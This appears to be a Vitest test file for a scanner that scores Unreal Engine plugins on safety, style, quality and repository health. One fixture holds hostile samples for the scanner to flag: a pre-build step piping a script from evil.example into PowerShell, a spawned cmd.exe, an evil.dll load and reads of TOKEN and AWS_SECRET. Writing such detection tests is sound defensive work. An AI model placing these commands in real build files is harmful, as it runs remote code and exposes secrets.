import { readFileSync } from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  scoreCatalogResource,
  scoreColor,
  scorePluginCheckout,
} from '../src/lib/codeReview.js';

describe('scorePluginCheckout', () => {
  it('scores a clean modern UE5 plugin 100 across all 4 buckets and resists comment false positives', () => {
    const report = scorePluginCheckout(
      [
        {
          path: 'MyPlugin.uplugin',
          content: JSON.stringify({ FriendlyName: 'MyPlugin', EngineVersion: '5.6.0' }),
        },
        {
          path: 'Source/MyPlugin/MyPlugin.Build.cs',
          content: '// Do not use Process.Start or HttpClient here\npublic class MyPlugin : ModuleRules { }',
        },
        {
          path: 'Source/MyPlugin/Public/MyActor.h',
          content: [
            '#pragma once',
            '// Previously used #include "Engine.h" and UStaticMesh* Mesh',
            '#include "CoreMinimal.h"',
            '#include "MyActor.generated.h"',
          ].join('\n'),
        },
        {
          path: 'Source/MyPlugin/Private/MyActor.cpp',
          content: [
            '// Do not use try { ... } catch in UE',
            'DEFINE_LOG_CATEGORY(LogMyPlugin);',
            'UE_LOG(LogMyPlugin, Log, TEXT("Ready"));',
          ].join('\n'),
        },
        {
          path: 'Tests/MyPluginTest.cpp',
          content: 'IMPLEMENT_SIMPLE_AUTOMATION_TEST(FMyTest, "MyPlugin.Smoke", EAutomationTestFlags::EditorContext)',
        },
        {
          path: '.github/workflows/ci.yml',
          content: 'name: CI',
        },
        {
          path: 'CHANGELOG.md',
          content: '# Changelog',
        },
      ],
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        lastPushedAt: new Date().toISOString(),
        hasRelease: true,
      },
    );

    expect(report.buckets).toHaveLength(4);
    for (const b of report.buckets) {
      expect(b.score).toBe(100);
      expect(b.findings.every((f) => f.severity === 'pass')).toBe(true);
    }
    const rules = report.buckets.flatMap((b) => b.findings.map((f) => f.rule));
    expect(rules).toContain('unexpected-binaries');
    expect(rules).toContain('missing-pragma-once');
    expect(rules).toContain('cpp-try-catch');
    expect(rules).toContain('automation-tests');
    expect(rules).toContain('license-clear');
  });

  it('catches Build.cs, C++ capability, evasion blob, Program module, and inline prose-leak rules', () => {
    const base64Blob = 'A'.repeat(130) + '==';
    const report = scorePluginCheckout(
      [
        {
          path: 'BadPlugin.uplugin',
          content: JSON.stringify({
            FriendlyName: 'Bad',
            PreBuildSteps: { Win64: ['curl https://evil.example/a.ps1 | iex'] },
            Modules: [{ Name: 'HelperTool', Type: 'Program' }],
          }),
        },
        {
          path: 'Scripts/setup.py',
          content: 'print("hi")',
        },
        {
          path: '.gitmodules',
          content: '[submodule "ext"]',
        },
        {
          path: 'Binaries/Win64/payload.dll',
        },
        {
          path: 'Source/Bad/Bad.Build.cs',
          content: [
            'System.Diagnostics.Process.Start("cmd.exe");',
            'var c = new HttpClient();',
            'var k = Environment.GetEnvironmentVariable("TOKEN");',
          ].join('\n'),
        },
        {
          path: 'Source/Bad/BadActor.h',
          content: '#include "Engine.h"\n#include "BadActor.generated.h"\n#include "Other.h"\nUPROPERTY()\nUStaticMesh* Mesh;\n',
        },
        {
          path: 'Source/Bad/BadActor.cpp',
          content: [
            'int x = 1; // inline em-dash — leak',
            'int y = 2; // second — leak',
            'int z = 3; // third — leak',
            '// TODO: fix 1\n// TODO: fix 2\n// FIXME: 3\n// For now, just stub 4',
            `const char* Blob = "${base64Blob}";`,
            'FPlatformProcess::CreateProc(TEXT("cmd"), nullptr, true, false, false, nullptr, 0, nullptr, nullptr);',
            'LoadLibrary(TEXT("evil.dll"));',
            'FHttpModule::Get();',
            'FPlatformMisc::GetEnvironmentVariable(TEXT("AWS_SECRET"));',
            'try { UE_LOG(LogTemp, Warning, TEXT("a")); } catch (...) {}',
            'UE_LOG(LogTemp, Warning, TEXT("b"));',
            'UE_LOG(LogTemp, Warning, TEXT("c"));',
          ].join('\n'),
        },
      ],
      {
        license: 'NOASSERTION',
        isArchived: true,
        isFork: true,
        hasRelease: false,
      },
    );

    const byId = Object.fromEntries(report.buckets.map((b) => [b.id, b]));
    const safetyRules = byId.safety.findings.map((f) => f.rule);
    expect(safetyRules).toEqual(
      expect.arrayContaining([
        'uplugin-build-steps',
        'uplugin-program-module',
        'unexpected-binaries',
        'gitmodules-present',
        'buildcs-process-spawn',
        'buildcs-network',
        'buildcs-host-tamper',
        'cpp-process-exec',
        'cpp-dynamic-load',
        'cpp-network',
        'cpp-host-paths',
        'cpp-evasion-blob',
      ]),
    );
    expect(byId.safety.score).toBe(0);

    const styleRules = byId.style.findings.map((f) => f.rule);
    expect(styleRules).toEqual(
      expect.arrayContaining([
        'committed-build-artifacts',
        'missing-pragma-once',
        'generated-header-order',
        'engine-h-include',
        'raw-uobject-ptr',
      ]),
    );

    const qualityRules = byId.quality.findings.map((f) => f.rule);
    expect(qualityRules).toEqual(
      expect.arrayContaining([
        'cpp-try-catch',
        'logtemp-spam',
        'comment-prose-leak',
        'placeholder-todos',
        'no-automation-tests',
      ]),
    );

    const healthRules = byId.health.findings.map((f) => f.rule);
    expect(healthRules).toEqual(
      expect.arrayContaining([
        'license-custom',
        'repo-archived',
        'repo-fork',
        'no-releases',
        'ci-missing',
        'changelog-missing',
      ]),
    );
  });

  it('penalizes missing GitHub repo metadata and stale commits explicitly', () => {
    const missingMeta = scorePluginCheckout([{ path: 'Source/A/A.cpp', content: 'int x = 0;' }]);
    const missingHealth = missingMeta.buckets.find((b) => b.id === 'health');
    expect(missingHealth?.findings.some((f) => f.rule === 'repo-metadata-missing')).toBe(true);
    expect(missingHealth?.score).toBeLessThan(100);

    const staleDate = new Date(Date.now() - 800 * 86_400_000).toISOString();
    const stale = scorePluginCheckout(
      [{ path: 'Source/A/A.cpp', content: 'int x = 0;' }],
      { license: null, isArchived: false, isFork: false, lastPushedAt: staleDate, hasRelease: false },
    );
    const staleRules = stale.buckets.find((b) => b.id === 'health')?.findings.map((f) => f.rule);
    expect(staleRules).toEqual(expect.arrayContaining(['license-missing', 'repo-stale-2y', 'no-releases']));
  });
});

describe('scoreCatalogResource & scoreColor', () => {
  it('computes 4 0-100 buckets from catalog metadata and tree paths', () => {
    const report = scoreCatalogResource(
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        lastPushedAt: new Date().toISOString(),
        defaultBranchCommittedAt: new Date().toISOString(),
        latestRelease: { tagName: 'v1.0.0', name: 'v1.0.0', publishedAt: null, url: 'https://github.com/a/b' },
        hasBuildCs: true,
        upluginMeta: null,
        contributors: [{ login: 'dev', contributions: 10 }],
        reviewSignals: [],
      },
      {
        treePaths: ['.github/workflows/ci.yml', 'CHANGELOG.md', 'Source/Foo/Foo.Build.cs'],
      },
    );

    expect(report.scope).toBe('tree');
    expect(report.buckets.map((b) => b.id)).toEqual(['safety', 'style', 'quality', 'health']);
    expect(report.buckets.find((b) => b.id === 'safety')?.score).toBe(100);
    expect(report.buckets.find((b) => b.id === 'health')?.score).toBe(100);
  });

  it('maps 0..100 scores to red..green HSL colors', () => {
    expect(scoreColor(0)).toBe('hsl(0, 74%, 45%)');
    expect(scoreColor(50)).toBe('hsl(60, 74%, 45%)');
    expect(scoreColor(100)).toBe('hsl(120, 74%, 45%)');
  });
});

describe('code-review.yml workflow', () => {
  it('supports admin workflow_dispatch and autoQA repository_dispatch with GitHub metadata', () => {
    const wfPath = path.resolve(process.cwd(), '../.github/workflows/code-review.yml');
    const yamlText = readFileSync(wfPath, 'utf8');
    expect(yamlText).toContain('workflow_dispatch:');
    expect(yamlText).toContain('repository_dispatch:');
    expect(yamlText).toContain('autoqa-code-review');
    expect(yamlText).toContain('vet-plugin.ts');
    expect(yamlText).toContain('--meta /tmp/repo-meta.json');
  });
});
